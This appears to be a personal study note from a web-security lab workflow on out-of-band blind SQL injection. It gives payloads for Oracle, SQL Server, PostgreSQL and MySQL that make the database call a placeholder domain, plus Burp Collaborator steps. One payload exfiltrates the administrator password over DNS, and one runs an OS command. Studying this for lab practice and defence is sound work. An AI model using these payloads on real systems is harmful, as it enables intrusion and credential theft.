---
tags:
  - web
  - sqli
  - blind-sqli
  - oast
  - burp-suite
---
# SQLi - Out-of-Band (OAST) Blind SQLi

In **OAST (Out-of-Band Application Security Testing)** SQLi, the application does not return data or visible delays in the HTTP response. Instead, you force the database to make an external DNS or HTTP request to a server you control (such as **Burp Collaborator**).

## Payloads by DBMS (Replace `YOUR_DOMAIN` with a fresh Collaborator domain)

### Oracle (Most common in OAST labs)
```sql
TrackingId=x'||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://YOUR_DOMAIN/"> %remote;]>'),'/l') FROM dual)--

-- Data exfiltration via subdomain
'||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.YOUR_DOMAIN/"> %remote;]>'),'/l') FROM dual)--

-- Alternative
TrackingId=x'||(SELECT UTL_INADDR.get_host_address('YOUR_DOMAIN') FROM dual)--
```

### Microsoft SQL Server
```sql
TrackingId=x'; exec master..xp_dirtree '//YOUR_DOMAIN/a'--
```

### PostgreSQL
```sql
TrackingId=x'; copy (SELECT '') to program 'nslookup YOUR_DOMAIN'--
```

### MySQL (Windows only)
```sql
TrackingId=x'+UNION+SELECT+LOAD_FILE('\\\\YOUR_DOMAIN\\a')--

-- Alternative
TrackingId=x' UNION SELECT 1 INTO OUTFILE '\\\\YOUR_DOMAIN\\a'--
```

## Workflow in Burp Suite
1. In **Repeater** (Raw tab), replace the `TrackingId` cookie value with a payload above.
2. Send the request, then open **Burp Collaborator** → **Poll now**.
3. If a **DNS** interaction appears, you have confirmed the DBMS.
4. Use a fresh Collaborator token/domain when testing each new payload.

## Related
- [[SSRF - Blind SSRF & OAST]]
- [[SQLi - Time-Based Blind SQLi]]